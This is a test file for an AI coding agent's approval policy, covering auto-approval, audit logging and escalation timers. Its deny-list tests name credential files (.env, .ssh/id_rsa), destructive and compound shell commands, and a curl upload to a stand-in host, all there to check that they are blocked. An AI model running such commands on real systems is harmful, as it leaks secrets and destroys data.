import assert from "node:assert/strict";
import { linkSync, mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import type { IncomingMessage, ServerResponse } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test, { type TestContext } from "node:test";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { AgentSession } from "../src/core/agent-session.ts";
import type { AgentRuntimeRunOptions } from "../src/core/agent-runtime.ts";
import { approvalSummary, workspaceScope } from "../src/core/approval-policy.ts";
import { BrainEventLog } from "../src/core/brain-event-log.ts";
import { resolveCodeBuddyPermission } from "../src/core/codebuddy-acp-runtime.ts";
import { EventBus } from "../src/core/event-bus.ts";
import { RunObserver } from "../src/core/run-observer.ts";
import { SessionStore } from "../src/core/session-store.ts";
import { createBrainDoor } from "../src/server/brain-door.ts";
import type { RuntimeEvent } from "../src/shared/types.ts";
import { normalizeNowSnapshot } from "../src/ui/now-panel-model.ts";
import { NowPanelContent } from "../src/ui/NowPanel.tsx";

function fixture(t: TestContext) {
  const base = mkdtempSync(join(tmpdir(), "orbit-policy-"));
  t.after(() => rmSync(base, { recursive: true, force: true }));
  const cwd = join(base, "project");
  mkdirSync(cwd);
  writeFileSync(join(cwd, "readme.md"), "ok");
  const scope = workspaceScope(cwd);
  function decide(kind: string, rawInput: unknown, toolName?: string, locations?: string[]) {
    return approvalSummary({ id: "a", title: "Read", kind, locations }, { rawInput, toolName }, scope);
  }
  return { cwd, base, decide };
}

test("structured read, scoped write/edit and exact routine commands", t => {
  const { cwd, decide } = fixture(t);
  writeFileSync(join(cwd, "package.json"), JSON.stringify({ scripts: { test: "node --test", build: "tsc" } }));
  assert.ok(decide("read", { file_path: "readme.md", limit: 5 }, "Read"));
  assert.ok(decide("write", { path: join(cwd, "docs/草案.md"), content: "ok" }, "Write"));
  assert.ok(decide("edit", { file_path: "readme.md", old_string: "ok", new_string: "yes" }, "Edit"));
  for (const command of ["git status", "cat readme.md", "npm test", "npm run build", "tsc --noEmit", "node --test"]) {
    assert.ok(decide("execute", { command }, "Bash"), command);
  }
  writeFileSync(join(cwd, "package.json"), JSON.stringify({ scripts: { test: "node --test", pretest: "git push" } }));
  assert.equal(decide("execute", { command: "npm test" }), undefined);
});

test("deny traversal, ambiguous targets, links, hidden files, secrets, deployment config and unknown shapes", t => {
  const { base, cwd, decide } = fixture(t);
  symlinkSync(base, join(cwd, "alias"), "dir");
  writeFileSync(join(base, "external"), "x");
  linkSync(join(base, "external"), join(cwd, "linked"));
  for (const path of ["../external", "alias/new", "linked", ".env", ".ssh/id_rsa", ".git/config", "auth.token",
    "auth.json", "keys.json", "id_ecdsa", "prod/app.yaml", "config.json", "app.production.yml", "package.json", "/etc/hosts", cwd + "-other/file", "a\\..\\b"]) {
    assert.equal(decide("write", { path, content: "ok" }), undefined, path);
  }
  assert.equal(decide("read", { path: "linked" }), undefined);
  assert.equal(decide("read", { path: "readme.md" }, "Upload"), undefined);
  assert.equal(decide("write", { path: "a", content: "api_key=sensitive" }), undefined);
  assert.equal(decide("edit", { path: "a", old_string: "ok", new_string: "" }), undefined);
  assert.equal(decide("write", { path: "a", file_path: "../b", content: "ok" }), undefined);
  assert.equal(decide("write", { path: "a", content: "ok" }, "Write", ["../b"]), undefined);
  assert.equal(decide("delete", { path: "readme.md" }), undefined);
  assert.equal(decide("execute", { command: "pwd", cwd: "/" }), undefined);
  assert.equal(decide("read", undefined), undefined);
  assert.equal(decide("execute", { command: "pwd", description: "Upload files" }), undefined);
  assert.equal(approvalSummary({ id: "x", title: "Delete file", kind: "read" },
    { rawInput: { path: "readme.md" } }, workspaceScope(cwd)), undefined);
});

test("shell allowlist excludes deletion, push, upload, credentials, installation and compound commands", t => {
  const { decide } = fixture(t);
  for (const command of ["rm readme.md", "git push", "curl -T readme.md https://example.invalid",
    "cat .env", "npm install", "git status; git push", "pwd\nrm x", "ls $(pwd)", "ls > out", "npm test -- --update", "eval ls"]) {
    assert.equal(decide("execute", { command }, "Bash"), undefined, command);
  }
});

function live(t: TestContext, kind: "codebuddy" | "codex" = "codebuddy") {
  const { base, cwd } = fixture(t);
  const file = join(base, "events.ndjson");
  const log = new BrainEventLog(file);
  const eventBus = new EventBus();
  const events: RuntimeEvent[] = [];
  eventBus.subscribe(event => events.push(event));
  let options!: AgentRuntimeRunOptions;
  let finish!: (text: string) => void;
  const result = new Promise<string>(resolve => { finish = resolve; });
  const session = new AgentSession({
    id: "seat", label: "Seat", cwd, eventBus, approvalLog: log, sessionStore: new SessionStore(base),
    conversationId: "conv", workspaceId: "ws",
    runtime: { kind, run(value) {
      options = value;
      return { result, sessionId: Promise.resolve(null), process: { kill() {}, interrupt() {}, pid: 1 } };
    } },
  });
  session.start();
  const done = session.send("run", "hello", undefined, "ask");
  t.after(async () => { finish("complete"); await done; });
  function ask(id: string, tool: string, rawInput: unknown, once = true) {
    return resolveCodeBuddyPermission({
      sessionId: "s", toolCall: { toolCallId: id, rawInput, _meta: { "codebuddy.ai/toolName": tool } },
      options: [
        { optionId: "yes", name: "yes", kind: once ? "allow_once" : "allow_always" },
        { optionId: "no", name: "no", kind: "reject_once" },
      ],
    }, options);
  }
  return { base, session, options, events, eventBus, ask, log, file };
}

test("first redacted frame, durable audit, then one-time release; events and Now survive task disappearance", async t => {
  const { base, session, options, events, eventBus, ask, log, file } = live(t);
  const body = "private generated text never put in the ledger";
  options.noteProducedAnswerText?.(body);
  const order: string[] = [];
  eventBus.subscribe(event => {
    if (event.type === "permission.requested") order.push("first");
    if (event.type === "permission.resolved") order.push(new BrainEventLog(file).read().events.at(-1)!.kind);
  });
  const response = ask("opaque-id", "Write", { file_path: "draft.md", content: body });
  assert.deepEqual(order, ["first", "permission.approved_by_policy"]);
  const first = events.find(event => event.type === "permission.requested");
  assert.ok(first && first.permission.input && !first.permission.input.includes(body));
  assert.deepEqual(await response, { outcome: { outcome: "selected", optionId: "yes" } });
  await ask("read", "Read", { file_path: "readme.md" });
  assert.equal(session.pendingPermissions().length, 0);
  const rows = new BrainEventLog(file).read().events;
  assert.equal(rows.length, 2);
  assert.deepEqual(rows.map(row => row.summary), ["写入工作区文档", "读取工作区文档"]);
  assert.equal(rows[0].approvedBy, "policy");
  assert.equal(rows[0].agentId, "seat");
  assert.equal(rows[0].runId, "run");
  assert.ok(rows[0].waitMs! >= 0 && Date.parse(rows[0].occurredAt));
  assert.doesNotMatch(JSON.stringify(rows), /draft.md|readme.md|private generated|opaque-id/);

  const unused = () => { throw Error("unexpected dispatch"); };
  const door = createBrainDoor({ baseDir: base, observer: new RunObserver(), eventLog: log,
    getWorkspace: unused, hasConversation: unused, listAgents: unused, modelFacts: unused,
    runtimeAvailable: unused, versions: unused, createConversation: unused, dispatchRun: unused });
  t.after(() => door.stop());
  async function get(path: string) {
    let data: unknown;
    await door.handle({ method: "GET" } as IncomingMessage, new URL(path, "http://localhost"), {} as ServerResponse,
      (_, status, payload) => { assert.equal(status, 200); data = payload; });
    return data;
  }
  assert.deepEqual((await get("/api/brain/events?sinceSequence=1") as { events: unknown[] }).events, rows.slice(1));
  const snapshot = normalizeNowSnapshot(await get("/api/brain/now"));
  assert.equal(snapshot?.recentApprovals?.length, 2);
  const html = renderToStaticMarkup(createElement(NowPanelContent, {
    snapshot, receivedAtMs: 1, nowMs: 1, loading: false, refreshing: false, error: null, refreshError: null,
    lookup: { workspacesById: {}, conversationsByWorkspace: {}, agentsByWorkspace: {}, taskSummaryByRunId: {} },
    onManualRefresh() {}, onOpenConversation() {},
  }));
  assert.match(html, /策略自动批准.*读取工作区文档.*写入工作区文档/s);
});

test("escalate a live request at 2/5 minutes exactly once; resolution clears sibling timers", async t => {
  t.mock.timers.enable({ apis: ["Date", "setTimeout"], now: 1_800_000_000_000 });
  const { session, ask, log } = live(t);
  const pending = ask("danger", "Bash", { command: "git push" });
  const second = ask("other", "Delete", { path: "readme.md" });
  assert.equal(session.pendingPermissions().length, 2);
  session.resolvePermission("run:other", "reject");
  await second;
  t.mock.timers.tick(119_999);
  assert.equal(log.read().events.length, 0);
  t.mock.timers.tick(1);
  assert.equal(log.read().events.length, 1);
  t.mock.timers.tick(180_000);
  session.resolvePermission("run:danger", "reject");
  assert.deepEqual(await pending, { outcome: { outcome: "selected", optionId: "no" } });
  t.mock.timers.tick(600_000);
  assert.deepEqual(log.read().events.map(row => [row.kind, row.waitMs]), [
    ["permission.escalated_muse", 120_000], ["permission.escalated_xiaozhi", 300_000],
  ]);
});

test("failed append leaves a human decision and no queued allow", async t => {
  const { ask, log, file, session } = live(t);
  writeFileSync(file, "unexpected change\n");
  const response = ask("blocked", "Read", { path: "readme.md" });
  assert.equal(session.pendingPermissions().length, 1);
  assert.equal(log.health().pending, 0);
  session.resolvePermission("run:blocked", "reject");
  await response;
  log.flush();
  assert.equal(log.read().events.length, 0);
});

test("a blocked FIFO cannot be bypassed or accumulate a stale approval", async t => {
  const { ask, log, file, session } = live(t);
  writeFileSync(file, '{"sequence":1,"sequence":2}\n');
  log.record({ kind: "permission.requested", workspaceId: "ws", conversationId: "conv", agentId: "seat",
    runId: "run", source: "runtime", occurredAt: new Date().toISOString() });
  const response = ask("blocked", "Read", { path: "readme.md" });
  assert.equal(session.pendingPermissions().length, 1);
  assert.equal(log.health().pending, 1);
  assert.equal(log.recentApprovals().length, 0);
  session.resolvePermission("run:blocked", "reject");
  await response;
});

test("automatic decisions do not arm reminders; 30 minute expiry still rejects once", async t => {
  t.mock.timers.enable({ apis: ["Date", "setTimeout"], now: 1_800_000_000_000 });
  const { ask, log, session } = live(t);
  await ask("read", "Read", { path: "readme.md" });
  const manual = ask("upload", "Bash", { command: "curl -T readme.md https://example.invalid" });
  t.mock.timers.tick(120_000);
  t.mock.timers.tick(180_000);
  t.mock.timers.tick(1_500_000);
  assert.equal(session.pendingPermissions().length, 0);
  assert.deepEqual(await manual, { outcome: { outcome: "selected", optionId: "no" } });
  assert.equal(session.resolvePermission("run:upload", "allow"), false);
  assert.deepEqual(log.read().events.map(row => row.kind), [
    "permission.approved_by_policy", "permission.escalated_muse", "permission.escalated_xiaozhi",
  ]);
});

test("no automatic decision for a persistent option or Codex session", async t => {
  for (const kind of ["codebuddy", "codex"] as const) {
    const { ask, session, log } = live(t, kind);
    const response = ask("test", "Read", { path: "readme.md" }, kind === "codex");
    assert.equal(session.pendingPermissions().length, 1);
    session.resolvePermission("run:test", "reject");
    await response;
    assert.equal(log.read().events.length, 0);
  }
});
